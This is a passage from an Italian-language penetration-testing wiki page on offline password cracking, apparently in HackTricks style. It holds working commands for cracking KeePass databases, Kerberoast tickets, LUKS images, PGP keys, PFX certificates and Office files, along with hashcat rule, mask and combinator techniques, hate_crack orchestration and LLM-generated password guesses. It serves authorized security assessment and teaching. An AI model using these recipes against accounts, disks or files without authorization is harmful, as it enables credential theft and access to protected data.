sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Immagine LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Metodo 1

Installazione: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Metodo 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Un altro tutorial sul brute force di LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Chiave privata PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Chiave master DPAPI

Usa [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) e poi john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Colonna protetta da password in OpenOffice

Se hai un file xlsx con una colonna protetta da password, puoi rimuovere la protezione:

- **Caricalo su Google Drive** e la password verrà rimossa automaticamente
- Per **rimuoverla** **manualmente**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Certificati PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Strumenti

**Esempi di hash:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Identificatore di hash

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Liste di parole

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Strumenti per generare liste di parole**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Generatore avanzato di sequenze di digitazione sulla tastiera, con caratteri di base, mappatura dei tasti e percorsi configurabili.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Mutazione di John

Leggi _**/etc/john/john.conf**_ e configuralo

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Attacchi con Hashcat

- **Attacco con lista di parole** (`-a 0`) con regole

**Hashcat** include già una **cartella contenente regole** , ma puoi trovare [**altre regole interessanti qui**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Spiega e analizza i file delle regole

Le regole di Hashcat eseguono gli opcode da sinistra a destra. È facile interpretarle male quando le operazioni agiscono sulla posizione zero: `^e ^h ^t` antepone `e`, poi `h`, poi `t`, trasformando così `password` in `thepassword`. Le sostituzioni confrontano i byte distinguendo tra maiuscole e minuscole, quindi una regola come `sa@` non produce alcun effetto su una `A` maiuscola. Prima di dedicarvi tempo GPU, provate le regole poco familiari su parole di base rappresentative in minuscolo, maiuscolo e con maiuscole e minuscole miste.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) può mostrare ogni candidato intermedio e riepilogare la distribuzione degli opcode di un intero file di regole. I conteggi statici degli opcode rivelano se un file si limita perlopiù ad aggiungere caratteri in coda o in testa, a sostituirli o a troncarli. Non dimostrano che una regola riuscirà a decifrare una password, ma aiutano a scegliere un insieme di regole adatto ai modelli di password osservati nella popolazione obiettivo.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Ridurre le regole ridondanti con i log di debug

La modalità di debug di Hashcat registra le trasformazioni delle regole separatamente dal normale output di stato e dei risultati. La modalità `4` scrive `baseword:rule:candidate`; la modalità `5` aggiunge la wordlist sorgente. Impostate sempre esplicitamente `--debug-file`. Altrimenti Hashcat apre `hashcat.debugfile` nella propria directory del profilo e il reindirizzamento dello stdout cattura il flusso della console anziché questi record. I file di debug vengono aperti in modalità append, quindi prima di una nuova misurazione eliminate o ruotate un eventuale file precedente e proteggetelo, perché contiene parole di base e candidati in testo in chiaro.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Usate `frequency` per individuare le regole applicate più spesso, `basewords` per misurare la copertura degli input distinti e `candidates` per contare gli output distinti. Di solito, la classificazione dei candidati è il punto di partenza migliore per ridurre le regole, perché anche una regola applicata spesso può far convergere molti input sugli stessi candidati duplicati. Copiate le regole di maggior valore in un file più piccolo, eseguitelo di nuovo sugli hash rimanenti e confrontate i report tra un'esecuzione e l'altra. La modalità `5` mostra anche se ogni wordlist sorgente contribuisce con parole di base utili; forzate l'interpretazione con `--debug-mode 4` o `--debug-mode 5` quando i due punti nei dati rendono ambigua la rilevazione automatica.<sup>[[6]](#references)[[9]](#references)</sup>

- Attacco **combinatore di wordlist**

Con hashcat è possibile **combinare 2 wordlist in 1** .\
Se la prima lista contenesse la parola **"hello"** e la seconda avesse 2 righe con le parole **"world"** e **"earth"**. Verrebbero generate le parole `helloworld` e `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Attacchi combinatori basati sulla grammatica (esempio con un documento Office cifrato)

Una password può essere lunga e contenere diverse classi di caratteri, ma avere comunque uno **spazio di ricerca effettivo** ridotto se segue una grammatica nota. Per un documento Office cifrato ottenuto durante una valutazione autorizzata, `office2john.py` estrae il record di verifica della password; questo consente di effettuare tentativi in locale, senza blocchi, limitazioni della frequenza o MFA online. Non aggira la cifratura del documento.<sup>[[2]](#references)[[5]](#references)</sup>

Rimuovete il campo del nome file che John antepone, così che Hashcat riceva solo il verificatore:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Seleziona `-m` dal prefisso estratto, non dall’estensione del file. Hashcat associa `$office$*2007*`, `$office$*2010*` e `$office$*2013*` alle modalità `9400`, `9500` e `9600`; i record legacy `$oldoffice$0/$1` e `$oldoffice$3/$4` usano rispettivamente le modalità `9700` e `9800`.<sup>[[3]](#references)</sup>

Se le informazioni sul riutilizzo delle password, sulle policy, sui suggerimenti o su persone che conoscono l’utente rivelano una struttura grammaticale come `<word><number><optional !><word>`, materializza il prefisso enumerabile in modo indipendente come dizionario sinistro. Questo esempio verifica i numeri da `0` a `99`; sostituisci l’intervallo e le trasformazioni con elementi emersi dalla valutazione.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

La modalità di attacco `1` di Hashcat aggiunge ogni riga del dizionario destro a ogni riga del dizionario sinistro; i file contenenti rispettivamente `L` e `R` righe producono `L × R` candidati prima di applicare qualsiasi regola. Il comando seguente è specifico per un record legacy `$oldoffice$3/$4`; modifica la modalità per gli altri formati Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Questo schema di preelaborazione si applica anche ad altri formati verificabili offline: enumera solo le maiuscole e minuscole, le date, i separatori, le cifre o la punteggiatura plausibili per un componente, quindi combinalo con il componente restante invece di forzare a bruteforce l’intera lunghezza nominale.<sup>[[4]](#references)[[5]](#references)</sup>

- **Attacco a maschera** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Convalida i file `.hcmask` prima di eseguire un attacco

Una riga malformata può passare inosservata tra maschere valide; convalida quindi l’intero file e lo spazio delle chiavi stimato prima di avviare l’attacco. HashcatRosetta segnala la riga non valida e restituisce un codice di stato diverso da zero se una qualsiasi maschera non è valida, rendendo il controllo adatto a script o pipeline CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Non normalizzare i file delle maschere con parser generici per CSV o testo. Hashcat supporta i set di caratteri personalizzati da `?1` a `?8`, interpreta `#` come commento solo quando è il primo byte e rimuove le sequenze di escape con barra rovesciata in un solo passaggio, prima di interpretare i token `?`. Pertanto, gli spazi iniziali prima di `#` fanno parte dei dati della maschera e le sequenze di escape possono determinare se una sequenza è un carattere letterale o un token di set di caratteri.<sup>[[6]](#references)[[9]](#references)</sup>

- Attacco Dizionario + maschera (`-a 6`) / Maschera + dizionario (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Passate Hashcat addestrate sul bersaglio con hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orchestra passate Hashcat locali dopo che hai un file di hash e conosci la relativa modalità Hashcat. Hashcat deve essere installato separatamente. Clona il repository con i submodule, esegui `make`, quindi avvia una sessione interattiva; la modalità d’esempio `1000` è NTLM, non un valore predefinito universale. I cloni esistenti devono eseguire `git submodule update --init --recursive` prima di usare le opzioni PCFG e PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Impara una struttura grammaticale dai testi in chiaro recuperati.** Esegui una passata iniziale con dizionario e regole, quindi addestra `pcfg_cracker` sui testi in chiaro pertinenti al bersaglio. Imposta `pcfgRuleset` in `config.json` sul ruleset addestrato e scegli PCFG (voce di menu `20`) per inviare a Hashcat strutture probabili in streaming, oppure PRINCE-LING (`21`) per creare una lista base PRINCE guidata dalla grammatica. Limita i due generatori con `pcfgMaxCandidates` e `pcfgPrinceLingMaxCandidates`; hate_crack non addestra la grammatica al posto tuo. PCFG apprende la probabilità di strutture come parola base seguita da cifre e simboli, a differenza della grammatica fissa dell’[esempio con combinatore](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Ricava regole a ritroso dalle password note.** Spoonman (menu `22`) prende un corpus in testo semplice, compreso il file `.out` non vuoto della sessione corrente, e ricava parole base composte da lettere minuscole e regole Hashcat che ricostruiscono le password osservate. Ordina le regole in base al numero di password del corpus che riproducono. Inizia dal livello che copre il 50% delle password e amplialo solo se l’aumento dello spazio delle chiavi è giustificato; combina le parole base ricavate con altri dizionari pertinenti quando la copertura è limitata dalla parola radice mancante, non dalla mutazione. Hashcat accetta al massimo 31 funzioni per regola e il suo alfabeto di posizioni raggiunge solo gli indici `0`–`35`; quando una password non è codificabile, Spoonman usa una parola base letterale e una regola no-op. I corpus molto grandi possono raggiungere il limite del contatore a memoria limitata, quindi controlla la copertura indicata invece di presumere una ricostruzione completa. Consulta [Comportamento delle regole Hashcat](#explain-and-profile-rule-files) prima di riutilizzare l’output autonomamente.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Scegli un generatore in base alle prove disponibili.** OMEN (`13`) addestra un modello di transizione tra caratteri a partire da un elenco di password ed elenca i candidati in ordine di probabilità, fino al limite di `omenMaxCandidates`. Il brute force Markov (`15`) può invece creare una tabella `.hcstat2` a partire dalle password recuperate nel file `.out` corrente o da un elenco selezionato e provare un intervallo incrementale di lunghezze. Quando le informazioni sul bersaglio sono in forma di testo anziché di password, N-gram (`16`) passa un corpus, anche in formato gzip, a `ngramX.bin`; la dimensione predefinita del gruppo è tre. Sono alternative, non tre copie dello stesso elenco di candidati.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Espandi solo insiemi piccoli e plausibili.** Permutation (`17`) riordina tutti i caratteri di ogni parola di input, quindi anche una sola parola di otto caratteri produce `8!` ordinamenti. Combipow (`19`) genera combinazioni non vuote di sottoinsiemi da un piccolo insieme di parole per passphrase; `-s` inserisce spazi e lo strumento rifiuta più di 63 righe di input. Combinator (`6`) può unire più dizionari con separatori tramite `--sepFill`; la concatenazione ordinaria di due dizionari è gestita dal [combinator nativo di Hashcat](#hashcat-attacks) qui sopra.<sup>[[13]](#references)[[14]](#references)</sup>

**Gestisci il budget degli attacchi iterativi.** Fingerprint (`5`) espande iterativamente le password appena recuperate usando frammenti di lunghezza crescente, anziché riespandere l’intero corpus a ogni ciclo; la soglia dello spazio delle chiavi delle combinazioni salta un passaggio `-a 1` troppo oneroso. Hybrid (`7`) prova decorazioni più economiche `?s?d` prima di maschere più ampie con prefisso/suffisso `?a`, mentre `hcatHybridMaxRuntime` limita la durata dell’esecuzione. È importante perché il costo di un passaggio ibrido è pari alla dimensione del dizionario moltiplicata per lo spazio della maschera: una maschera ampia applicata a un dizionario grande può superare di molto i passaggi iniziali.<sup>[[13]](#references)[[14]](#references)</sup>

**Genera candidati dalle password recuperate con un LLM locale.** Dopo che un passaggio iniziale ha prodotto un `<hashfile>.out` non vuoto, l’attacco LLM di hate_crack (menu principale `12`, sottomenu **password recuperate** `3`) può dedurre parole base specifiche del bersaglio, anni, suffissi e maiuscole/minuscole, quindi inviare nuovi candidati a Hashcat. I corpus piccoli possono includere nel prompt del modello i testi in chiaro recuperati; quelli più grandi vengono invece riassunti in statistiche. In questo modo si generalizzano le convenzioni osservate, invece di limitarsi a riproporre le [regole](#explain-and-profile-rule-files) o le [maschere](#hashcat-attacks) predefinite qui sopra.<sup>[[13]](#references)[[14]](#references)</sup>

Configura in `.env` di hate_crack un modello Ollama locale già servito; il modello non viene scaricato automaticamente. `OLLAMA_NO_CLOUD=true` rifiuta i modelli contrassegnati come cloud e gli indirizzi di endpoint esterni. Un endpoint localhost da solo non basta: Ollama può inoltrare a un servizio remoto un modello `-cloud` e i prompt possono contenere testi in chiaro recuperati o statistiche del corpus. Questa impostazione consente comunque endpoint sulla rete privata e non può escludere un proxy di trasporto; verifica quindi il percorso di inferenza prima di inviare dati dei clienti.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Confronta il rendimento dei candidati con quello dei passaggi più economici basati su regole, maschere e addestramento sul bersaglio prima di assegnare un budget maggiore. Il modello genera tentativi; Hashcat li verifica comunque rispetto agli hash.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Modalità di Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Craccare gli hash Linux: file /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Craccare gli hash Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Craccare gli hash delle applicazioni più comuni

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Dentro GoBruteforcer: impostazioni predefinite dei server generate dall'IA, password deboli e campagne incentrate sulla crittografia](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Codice sorgente del convertitore `office2john.py` di John the Ripper](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hash di esempio di Hashcat e modalità per Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Attacco combinatore di Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Pianificazione della gestione delle credenziali](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repository HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implementazione dei file di debug di Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Guida della riga di comando di Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: leggere la stele di Rosetta del cracking delle password](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repository e utilizzo di PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Repository e guida per l'utente di OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Issue originale di Spoonman e progettazione della derivazione delle regole](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repository hate_crack e documentazione degli attacchi](https://github.com/trustedsec/hate_crack)
- [14] [Novità di hate_crack dalla versione 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Policy di hate_crack per le destinazioni LLM](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Utilizzo di bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Tutorial sull’attacco a testo in chiaro noto con bkcrack](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Repository e utilizzo di BruteSpray](https://github.com/x90skysn3k/brutespray)
- [19] [Repository e utilizzo di bruter](https://github.com/vflame6/bruter)
- [20] [Guida per l’utente di Cobalt Strike: avvio del Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Impostazioni di configurazione di Neo4j: `dbms.security.auth_max_failed_attempts` e `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Blocco degli utenti in Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
